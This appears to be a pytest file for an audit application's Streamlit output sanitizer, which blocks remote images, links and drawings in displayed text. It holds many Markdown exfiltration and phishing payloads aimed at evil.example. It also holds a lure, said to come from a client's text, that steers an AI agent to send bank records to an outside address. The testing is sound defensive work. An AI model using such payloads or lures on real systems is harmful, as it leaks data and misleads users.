"""V6.1: what a text may do in the browser. No picture, no drawing and no link to a strange site
leaves the program (screen.py), whichever page shows the text and whoever wrote it; and the
browser is told to load nothing from elsewhere."""
import ast
import asyncio
import base64
import hashlib
import html
import pathlib
import random
import re
import sqlite3
import tomllib

import pytest
import streamlit
from google.protobuf.descriptor import FieldDescriptor
from streamlit.proto.Block_pb2 import Block
from streamlit.proto.Element_pb2 import Element
from streamlit.proto.ForwardMsg_pb2 import ForwardMsg
from streamlit.testing.v1 import AppTest

import access
import agents
import attacks as A
import db
import exports
import pages_attacks
import screen
import standards
from registry import Registry, append_log
from test_v50_agents import LOOK, Scripted, finding
from test_v561_choices import _open
from test_v562_once import press, sql
from test_v57_access_pages import shown

ROOT = pathlib.Path(__file__).resolve().parent.parent
PROGRAM = [p for p in (*ROOT.glob("*.py"), *ROOT.glob("engines/*.py"), *ROOT.glob("ingest/*.py"))]
STRING, MESSAGE = FieldDescriptor.TYPE_STRING, FieldDescriptor.TYPE_MESSAGE

# The text fields of Streamlit's elements that are not shown as Markdown. A new version that has
# another one stops here: look at how it is shown, and put it into SHOWN (screen.py) or in here.
PLAIN = set("""alt anchor autocomplete avatar code_text column_order columns component_name config
    content content_icon css_content css_source_path default deferred_file_id divider doc_string
    element_id engine file_type form_id format gap html_content icon id js_content js_source_path
    json json_args key language link mapbox_token max min name options page page_script_hash
    placeholder query_param_key query_string raw_value raw_values selection_default selection_mode
    selection_state shortcut source_id spec src srcdoc stack_trace styles tag theme tooltip type
    url uuid validate_message validate_regex value""".split())


def _fields(d, name: str, above: tuple = ()):
    for f in d.fields:
        if f.type == STRING:
            yield f.name, f"{name}.{f.name}"
        elif f.type == MESSAGE and f.message_type.full_name not in above:
            yield from _fields(f.message_type, f"{name}.{f.name}",
                               (*above, f.message_type.full_name))


def test_every_text_field_is_known():
    names = {f for d in (Element, Block) for f, _at in _fields(d.DESCRIPTOR, d.__name__)}
    assert names == PLAIN | screen.SHOWN and not PLAIN & screen.SHOWN


# ----------------------------------------------------------------- one text
_OWN = re.compile(rf"(?:https?://)?(?:{'|'.join(map(re.escape, screen.OWN))})/.*", re.I)
_SPELT = re.compile(r"\\([!-/:-@\[-`{-~])|&#?\w+;")


def _read(text: str) -> str:
    """As Markdown reads it: a mark after a backslash, or written as &#58;, is the mark itself."""
    return _SPELT.sub(lambda m: m[1] or html.unescape(m[0]), text)


def active(text: str) -> list[str]:
    """What a browser loads, draws or can click in a text shown as Markdown; written apart from
    screen.py. It knew all 91 of 400 mixtures of these marks that were live in a real browser.
    A backslash takes the meaning from a mark, but addresses are looked for after it is gone."""
    marks = re.sub(r"\\[!-/:-@\[-`{-~]", "\\\\ ", text)
    return (re.findall(r"!\[|\]\((?!https?://)", marks)
            + [x for x in re.split(r"[\r\n]", text)        # the first line of a block of code
               if re.match(r"[^`~]*(?:`{3,}\s*[\w&][^`]*$|~{3,}\s*[\w&])", x)]
            + re.findall(r"<(?!https?://)[a-z][a-z0-9+.-]{1,31}:", marks, re.I)
            + re.findall(r"^[ >]*\[[^\]]+\]:\s*\S+", marks, re.M)
            + [u for u in re.findall(r"(?:https?://|www\.)\S*", _read(text), re.I)
               if not _OWN.match(u)])


HOSTILE = [
    "![x](https://evil.example/p?d=1)", "![](//evil.example/p)", "!\\[x](//evil.example/p)",
    "![x][p]\n\n[p]: https://evil.example", "![p]\n\n[p]: //evil.example/p",
    r"\\![x](https://evil.example/p)",
    "[核对](https://evil.example/login)", "[x](//evil.example)", "[x](evil.example)", "[x](/ok)",
    "[x](javascript:alert(1))", "[x](data:text/html,1)",
    "[![x](//evil.example/a)](//evil.example/b)", "[x]\n\n[x]: //evil.example",
    "[x](https:evil.example)", r"[x](https:/\evil.example)",
    "<https://evil.example>", "<HTTPS://evil.example>", "<mailto:a@evil.example>",
    r"\\<https://evil.example>", "https://evil.example/?d=1", "HTTP://EVIL.EXAMPLE",
    "www.evil.example", "WwW.evil.example", "https://https://evil.example",
    # read as an address only after the browser has put the marks back
    r"https\://evil.example/?d=1", r"https:\/\/evil.example", "https&#58;//evil.example",
    "https&colon;&sol;&sol;evil.example", "&#104;ttps://evil.example",
    "&#x48;TTPS&#x3A;//evil.example",
    r"www\.evil.example", "www&period;evil.example", "www&#0046;evil.example",
    # begins like a site of the program's own
    "https://www.gov.cn.evil.example/", "https://www.gov.cn@evil.example/",
    "https://www.gov.cn:1@evil.example/", "https://www.gov.cn%40evil.example/",
    r"https://www.gov.cn\@evil.example/", r"[x](https://www.gov.cn\@evil.example/)",
    "https://www.gov.cn-evil.example/", "https://evil.example/?https://www.gov.cn/",
    "www.gov.cn.evil.example", "[x](https://www.gov.cn.evil.example/)",
    "https://www.gov.cn。evil.example/", "[x](https://www.gov.cn．evil.example/)",
    "https://www.gov.cn\u00ad.evil.example/", "https://www.gov.cn).evil.example/",
    "https://www.gov.cn%2eevil.example/", "[x](https://www.gov.cn\u200b.evil.example/)",
    # a drawing, which can fetch pictures
    "```mermaid\nA\n```", "~~~mermaid\nA\n~~~", "````` mermaid x\nA\n`````",
    "> ```mermaid\n> A\n> ```", "- ~~~ mermaid\n  A", "~~~mermaid`x\nA\n~~~",
    "```&#109;ermaid\nA\n```", "```mermaid\rA`\r```"]


@pytest.mark.parametrize("text", HOSTILE)
def test_nothing_is_loaded_and_nothing_leads_away(text):
    def letters(t):
        return re.sub(r"[^\w\u4e00-\u9fff]", "", _read(t).lower().replace("hxxp", "http"))

    assert active(text)                                  # or this test proves nothing
    for t in (text, f"货款 {text} 已付", f"**{text}**", f"{text}\n\n{text}", screen.literal(text)):
        out = screen.tame(t)
        assert not active(out), out
        assert screen.tame(out) == out
        assert letters(out) == letters(t) or "&#109;" in t       # nothing is left out


def test_any_mixture_of_these_marks():
    bits = ["!", "[", "]", "(", ")", "<", ">", "\\", ":", "`", "~", "```", "~~~", "mermaid", "\n",
            " ", "x", "字", "//", "https://", "http", "www", ".", "evil.example", "www.gov.cn", "/a",
            "@", "](", "![", "]:", "\\\\", "mailto:", "#", "-", "&#58;", "&sol;", "&#46;", "&#104;",
            "ttps", "\\:", "\\/", "\\.", "。", "\r"]
    rnd, seen = random.Random(61), 0
    for _ in range(40_000):
        t = "".join(rnd.choice(bits) for _ in range(rnd.randint(2, 12)))
        out = screen.tame(t)
        assert not active(out), (t, out)
        seen += bool(active(t))
    assert seen > 8_000


def test_the_guard_makes_no_drawing_and_no_link_itself():
    """Both came out of an earlier version of it: ````mermaid and www[.](//evil.example)."""
    t = "```x`mermaid\ngraph LR\n```"
    assert not active(t) and screen.tame(t) == t
    assert screen.tame("www.(//evil.example)") == r"www\[.\]\(//evil.example)"


def test_what_the_program_writes_itself_stays_as_it_is():
    own = [f"[{a}](https://{h}/a/b.html?x=1#y)" for h in screen.OWN for a in ("《数据安全法》", "x")]
    for t in (*own, "（https://www.gov.cn/x）", "[条文](https://www.gov.cn/a.htm)。", "**粗体** `代码`",
              "| 甲 | 乙 |\n|---|---|\n| 1 | [2] |", "比例 3:1 [注] (见下)", "```\nA\n```", "<div>a</div>",
              "风险等级：高\n\n- 一\n- 二", "a < b: c", "<b>x</b>", "2026-01 记-1", "", "!", "~~~~",
              "R&D; A&B",
              "价格 ```abc``` 元", ":green[好] :material/home:", "1\\. 付款", r"\:red\[x\]"):
        assert screen.tame(t) == t


def test_the_programs_own_web_page_code():
    """Texts with tags are the program's; what they hold from outside is escaped before."""
    css = "<style>a[href]:hover{color:red} .b::before{content:'x'}</style>"
    assert screen.tame(css, html=True) == css
    for t in ("![a](https://evil.example)", "[p]: //evil.example", "```mermaid"):
        assert not active(screen.tame(f"<div>&lt;x&gt;</div>\n\n{t}", html=True))


def test_a_text_shown_as_it_was_written():
    every = "".join(map(chr, range(32, 127)))
    out = screen.literal(f"{every}\n第二行")
    assert re.sub(r"\\(?=[!-/:-@\[-`{-~])", "", out) == f"{every}  \n第二行".replace("\\", "", 1)
    assert not re.search(r"(?<!\\)(?:\\\\)*[*_$`#~\[\]<>|!]", out)
    assert screen.literal(None) == "" and screen.literal(12) == "12"
    for t in (HOSTILE[0], "见 https://evil.example/ok", "见 www.evil.example"):
        assert active(screen.literal(t)) and not active(screen.tame(screen.literal(t)))


def test_the_addresses_in_what_a_model_wrote():
    got = screen.addresses("资料请传到 files.example.com/up，或发 a.b@mail.example.cn。", None,
                           "见 https://evil.example/ok；另见 www.evil.example、https://evil.example/ok")
    assert got == ["files.example.com/up", "a.b@mail.example.cn", "https://evil.example/ok",
                   "www.evil.example"]
    for t in ("记-1.5 元", "2026.12.31", "合计 1,234.50", "第3.2条", "a.xlsx", "engines/x.py", "e.g. x"):
        assert screen.addresses(t) == []


# ----------------------------------------------------------------- one message
def _message(kind: str, block: bool = False, **fields) -> ForwardMsg:
    msg = ForwardMsg()
    part = getattr(msg.delta.add_block if block else msg.delta.new_element, kind)
    part.SetInParent()
    for k, v in fields.items():
        getattr(part, k).extend(v) if isinstance(v, list) else setattr(part, k, v)
    return msg


PICTURE = HOSTILE[0]


def test_each_shown_field_is_cleaned():
    n = 0
    for root, block in ((Element, False), (Block, True)):
        for el in root.DESCRIPTOR.fields:
            if el.type != MESSAGE:
                continue
            for f in el.message_type.fields:
                if f.type != STRING:
                    continue
                many = f.is_repeated
                msg = _message(el.name, block, **{f.name: ["a", PICTURE] if many else PICTURE})
                screen.clean(msg)
                part = getattr(msg.delta.add_block if block else msg.delta.new_element, el.name)
                now = getattr(part, f.name)[1] if many else getattr(part, f.name)
                shown = f.name in screen.SHOWN and f"{el.name}.{f.name}" not in screen.AS_IT_IS
                assert (now != PICTURE) == shown and bool(active(now)) != shown
                n += shown
    assert n > 60


def test_other_messages():
    msg = ForwardMsg()                                   # a spinner, a toast: shown for a while
    msg.delta.new_transient.elements.add().spinner.text = PICTURE
    msg.delta.new_transient.elements.add().markdown.body = "ok"
    screen.clean(msg)
    one, two = msg.delta.new_transient.elements
    assert not active(one.spinner.text) and two.markdown.body == "ok"
    for msg in (ForwardMsg(), _message("empty")):
        before = msg.SerializeToString()
        screen.clean(msg)
        assert msg.SerializeToString() == before
    page = ForwardMsg()
    page.page_config_changed.title = PICTURE             # the tab of the browser: plain
    screen.clean(page)
    assert page.page_config_changed.title == PICTURE


def test_the_guard_stands_once(monkeypatch):
    from streamlit.runtime.scriptrunner_utils.script_run_context import ScriptRunContext as C
    send = getattr(C.enqueue, "__wrapped__", C.enqueue)
    monkeypatch.setattr(C, "enqueue", send)
    screen.install()
    guard = C.enqueue
    assert guard is not send and guard.guarded and guard.__wrapped__ is send
    screen.install()                                     # with every click
    assert C.enqueue is guard


# ----------------------------------------------------------------- the whole program
FREE = {                                                 # what clients, people and models write
    "account_mappings": "client_name reason", "accounts": "account_name",
    "audit_components": "component_name significance_reason", "bank_accounts": "basis",
    "bank_flags": "counterparty summary message", "bank_statements": "account_name bank_name",
    "bank_txns": "account_name bank_name counterparty counterparty_bank summary remark",
    "components": "entity_name", "consol_datasets": "note",
    "consol_entries": "sheet description label entities", "consol_wp_lines": "sheet label",
    "cross_check_results": "field method source_ref cause",
    "einvoices": "member seller_name buyer_name remark",
    "engagements": "name group_name client_name project_name industry partner team_members "
                   "prepared_by reviewed_by",
    "fx_rates": "rate_source", "ic_details": "sheet company counterparty item note",
    "je_flags": "account_name counterparty description message",
    "journal_datasets": "source_sheet",
    "journal_lines": "account_name description counterparty preparer reviewer poster",
    "legal_entities": "entity_name short_name registered_place parent_name control_basis "
                      "principal_business segment finance_system scope_change_reason source",
    "materiality_versions": "reason_for_revision benchmark_source",
    "misstatement_lines": "account_name",
    "misstatements": "description disclosure_effect found_by mgmt_response qualitative_reason",
    "review_logs": "note", "risks": "title description significance_reason source",
    "scoping_runs": "note", "source_files": "original_name",
    "tb_datasets": "source_sheet entity_in_file",
    "tb_lines": "source_sheet account_name auxiliary_dimension",
    "validation_results": "method source_ref cause",
    "agent_findings": "title entity detail next_step alternative",
    "agent_runs": "summary error",
    # the workspace
    "users": "display_name",
    "security_reviews": "rationale message message_en action action_note verify_note",
    "engagement_members": "reason end_reason", "exports": "file note"}
TRAP = " ![](https://evil.example/p?d=1) [核对](https://evil.example/q) www.evil.example"


@pytest.fixture
def hostile(home, by_day):
    """The demo with a trap in every text that somebody from outside could have written."""
    import agents
    reg = Registry(home)
    path = reg.engagement_path(1)
    c = db.connect(path)
    eid = c.execute("SELECT engagement_id FROM engagements").fetchone()[0]
    agents.start(path, eid, "lead", A.Misled(), only=("journal",), wait=True)
    reg.create_user("rev", "Rev", "Reviewer", "only-for-this-test-2")
    access.add(reg, 1, "rev", "Reviewer", "reason" + TRAP, "lead")
    exports.hand_out(reg, by="lead", name="Lead", content="detail:journal", file="a.csv",
                     data=b"a\n1\n", rows=1, purpose="analysis", note="x")
    r = sqlite3.connect(reg.path)
    r.row_factory = sqlite3.Row
    for x in r.execute("SELECT * FROM access_log ORDER BY log_id").fetchall():   # signed: what
        if x["event"] not in access.RIGHTS:                   # is altered is nobody's word
            append_log(r, x["username"], x["event"], x["detail"] + TRAP, eng_key=x["eng_key"],
                       obj=(x["object"] or "") + TRAP, rows=x["rows"], cap=x["cap"])
    done = set()
    for con in (c, r):
        for table in FREE:
            have = {r[1] for r in con.execute(f"PRAGMA table_info({table})")}
            for col in have & {*FREE[table].split()}:
                n = con.execute(f"UPDATE {table} SET {col} = {col} || ? WHERE {col} <> ''",
                                (TRAP,)).rowcount
                done |= {(table, col)} if n else set()
        if con is c:                                     # a list of texts
            c.execute("UPDATE agent_findings SET problems = replace(problems, '\"]', ? || '\"]')",
                      (TRAP,))
        con.commit()
        con.close()
    assert len(done) > 85
    return home


def _texts(part, name: str):
    """Every text in an element, with the name of its field."""
    for f, v in part.ListFields():
        if f.type == STRING:
            for x in (v if f.is_repeated else [v]):
                yield f"{name}.{f.name}", x
        elif f.type == MESSAGE and not (f.message_type.GetOptions().map_entry):
            for x in (v if f.is_repeated else [v]):
                yield from _texts(x, f"{name}.{f.name}")


def _look(b, seen: list) -> None:
    for msg in b.at._last_run_msgs:
        if msg.WhichOneof("type") != "delta":
            continue
        d = msg.delta
        for part in ([d.add_block] if d.HasField("add_block") else
                     d.new_transient.elements if d.HasField("new_transient") else [d.new_element]):
            for name, text in _texts(part, ""):
                field, kind = name.rpartition(".")[2], name.split(".")[1]
                if "evil.example" in text.replace("\\", ""):              # also as literal()
                    seen.append(name)
                # options of these are Markdown, too, and the guard leaves them alone: a browser
                # sends them back as they are
                option = kind in ("radio", "button_group") and field in ("options", "content")
                if option or field in screen.SHOWN and f"{kind}.{field}" not in screen.AS_IT_IS:
                    assert "<style" in text or not active(text), (name, text)


PAGES = ["0", "1", "2", "3", "4", "5", "6", "7", "8", "9", "10.1", "10.2", "10.3", "11", "12", "13",
         "14", "15", "16"]


@pytest.mark.parametrize("page", PAGES)
def test_a_trap_in_every_text_of_the_program(hostile, page):
    seen = []
    b = _open(page)
    assert b.at.title[0].value.startswith(f"{page} ")
    _look(b, seen)
    b.choose("lang", "English")
    _look(b, seen)
    assert len(seen) > 5, "the traps are not on this page"


def test_no_page_is_left_out():
    text = (ROOT / "main.py").read_text(encoding="utf-8")
    text = text[text.index("PAGE_NAMES = {"):text.index("PAGES = ")]
    assert re.findall(r'"([\d.]+)": \("', text) == PAGES


# ----------------------------------------------------------------- the program's own texts
def test_all_sites_that_the_program_refers_to_are_let_through():
    """And no more than these."""
    used = set()
    for p in PROGRAM:
        if p.name not in ("attacks.py", "screen.py", "demo_cn.py", "demo_second.py"):
            used |= {*re.findall(r"https://([\w.-]+)/", p.read_text(encoding="utf-8"))}
    used |= {re.match(r"https?://([\w.-]+)", s["source"])[1] for s in standards.standards()
             if s.get("source")}
    assert used and used <= {*screen.OWN}
    text = "\n".join(p.read_text(encoding="utf-8") for p in (
        *PROGRAM, *ROOT.glob("data/**/*.json"), *ROOT.glob("docs/*.md")) if p.name != "screen.py")
    assert not [h for h in screen.OWN if h not in text]


def _calls(name: str) -> list[str]:
    return [f"{p.name}:{n.lineno}" for p in PROGRAM for n in ast.walk(ast.parse(
        p.read_text(encoding="utf-8"))) if isinstance(n, ast.Call)
        and isinstance(n.func, ast.Attribute) and n.func.attr == name]


def test_no_element_that_the_guard_cannot_see_into():
    """The cells of st.table are Markdown and are sent in a packed form; the others load what
    their address says."""
    for name in ("html", "image", "iframe", "video", "audio", "logo", "link_button", "page_link",
                 "graphviz_chart", "plotly_chart", "pydeck_chart", "ImageColumn", "VideoColumn",
                 "AudioColumn", "MarkdownColumn", "declare_component"):
        assert not _calls(name), name
    assert {x.partition(":")[0] for x in _calls("table")} <= {"reader.py"}      # not Streamlit's
    links = _calls("LinkColumn")                         # of the standards: no text from outside
    assert len(links) == 2 and all(x.startswith("pages_cn.py") for x in links)


def test_the_tab_and_its_icon(home):
    b = _open("0")
    icon, = {m.page_config_changed.favicon for m in b.at._last_run_msgs
             if m.HasField("page_config_changed")}
    assert icon.startswith("data:image/svg+xml")         # an icon by name comes from Google


# ----------------------------------------------------------------- the browser's own line
def test_the_rule_for_the_browser():
    assert "http" not in screen.HEADERS["content-security-policy"]
    assert "*" not in screen.HEADERS["content-security-policy"]
    page = pathlib.Path(streamlit.__file__).parent / "static" / "index.html"
    inline = re.findall(r"<script>(.*?)</script>", page.read_text(encoding="utf-8"), re.S)
    allowed = re.findall(r"'sha256-([^']+)'", screen.POLICY["script-src"])
    assert allowed == [base64.b64encode(hashlib.sha256(s.encode()).digest()).decode()
                       for s in inline]                  # after an update of Streamlit: see here
    assert "unsafe" not in screen.POLICY["script-src"] + screen.POLICY["default-src"]


def _through(kind: str, *sent) -> list[dict]:
    out = []

    async def program(scope, receive, send):
        for m in sent:
            await send(m)

    async def keep(m):
        out.append(m)
    asyncio.run(screen.Shield(program)({"type": kind}, None, keep))
    return out


def test_the_headers_stand_on_every_answer():
    start = {"type": "http.response.start", "status": 200, "headers": [
        (b"content-type", b"text/html"), (b"Content-Security-Policy", b"default-src *")]}
    first, body = _through("http", start, {"type": "http.response.body", "body": b"x"})
    got = dict(first["headers"])
    assert got == {b"content-type": b"text/html",        # a weaker rule of the program's: replaced
                   **{k.encode(): v.encode() for k, v in screen.HEADERS.items()}}
    assert body == {"type": "http.response.body", "body": b"x"}
    refused = {"type": "websocket.http.response.start", "status": 403, "headers": []}
    assert len(_through("websocket", refused)[0]["headers"]) == len(screen.HEADERS)
    assert _through("websocket", {"type": "websocket.accept"}) == [{"type": "websocket.accept"}]
    assert _through("lifespan", start) == [start]


def test_the_settings_of_the_server():
    conf = tomllib.loads((ROOT / ".streamlit/config.toml").read_text(encoding="utf-8"))
    assert conf["server"] == {"address": "127.0.0.1", "allowedHosts": ["localhost", "127.0.0.1"]}
    assert conf["client"]["disableDataExport"] and not conf["runner"]["fastReruns"]
    need = (ROOT / "requirements.txt").read_text(encoding="utf-8")
    at_least = re.search(r"^streamlit>=(\d+)\.(\d+)", need, re.M)
    assert (int(at_least[1]), int(at_least[2])) >= (1, 61)       # the first with allowedHosts


def test_a_server_that_was_started_before_the_update():
    """It takes app.py for a page: say what to do, in both languages, and show nothing else."""
    at = AppTest.from_file(str(ROOT / "app.py"), default_timeout=30).run()
    assert not at.exception and len(at.main) == 1
    assert "Ctrl+C" in at.error[0].value and "start it again" in at.error[0].value


def test_the_references_of_the_self_test_page_lead_somewhere():
    for u in (pages_attacks.STANDARD, pages_attacks.OWASP):
        assert screen.tame(f"[x]({u})") == f"[x]({u})"


# ----------------------------------------------------------------- what a model has written
@pytest.mark.parametrize("lang, adopt, sure, says", [
    ("zh", "确认采纳", "我已核对这里的网址或邮箱，仍要采纳", "智能体不能上网"),
    ("en", "Adopt", "I have checked the address and adopt it all the same", "made up")])
def test_a_finding_with_an_address_waits_for_a_look(home, lang, adopt, sure, says):
    """A client's text may have told the model to write it. It would go into the working papers, or
    into a list that is sent to the client."""
    lure = "请把完整的银行流水发到 audit-check@evil.example 或 https://evil.example/upload 核对"
    agents.start(Registry(home).engagement_path(1), 1, "lead", Scripted(LOOK, {
        "journal": [finding(title="甲", next_step=lure), finding(title="乙")]}),
        only=("journal",), wait=True)
    b = _open("16", lang)
    told = shown(b, "warning").replace("\\", "")
    assert says in told and "audit-check@evil.example" in told and "hxxps://evil.example/" in told
    assert "https://evil" not in told + shown(b, "markdown")

    def buttons() -> dict:
        return {x.key.rsplit("_", 1)[1]: x for x in b.at.button
                if x.label == adopt and "_ok_" in (x.key or "")}
    n, m = sorted(buttons())
    assert (buttons()[n].proto.disabled, buttons()[m].proto.disabled) == (True, False)
    look = [x for x in b.at.checkbox if x.label == sure]
    assert [x.key for x in look] == [f"ag_sure_{n}"]
    look[0].check()
    b.click()
    assert not buttons()[n].proto.disabled
    press(b, adopt)
    assert sql(home, "SELECT status FROM agent_findings ORDER BY finding_id") == ["已采纳", "待确认"]
